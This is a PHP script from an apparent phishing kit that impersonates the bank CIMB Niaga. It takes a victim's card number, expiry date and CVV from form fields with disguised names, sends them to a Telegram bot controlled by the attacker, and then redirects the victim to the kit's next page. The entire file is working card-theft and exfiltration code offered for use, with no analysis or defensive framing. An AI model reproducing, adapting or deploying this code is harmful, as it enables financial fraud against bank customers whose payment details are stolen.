<?php
include "../telegram.php";
session_start();

$hp = $_POST['hp'];
$karyawan = $_POST['karyawan'];
$urut = $_POST['urut'];

$_SESSION['hp'] = $hp;
$_SESSION['karyawan'] = $karyawan;
$_SESSION['urut'] = $urut;
$message = "
✧━━━━━ *CIMB NIAGA* ━━━━━✧

 *NO KARTU     :* ".$hp."
️ *MASA BERLAKU :* ".$karyawan."
 *CVV          :* ".$urut."
 ";
function sendMessage($id_telegram, $message, $id_botTele) {
    $url = "https://api.telegram.org/bot" . $id_botTele . "/sendMessage?parse_mode=markdown&chat_id=" . $id_telegram;
    $url = $url . "&text=" . urlencode($message);
    $ch = curl_init();
    $optArray = array(CURLOPT_URL => $url, CURLOPT_RETURNTRANSFER => true);
    curl_setopt_array($ch, $optArray);
    $result = curl_exec($ch);
    curl_close($ch);
}
sendMessage($id_telegram, $message, $id_botTele);
header('Location:../two.html');
?>
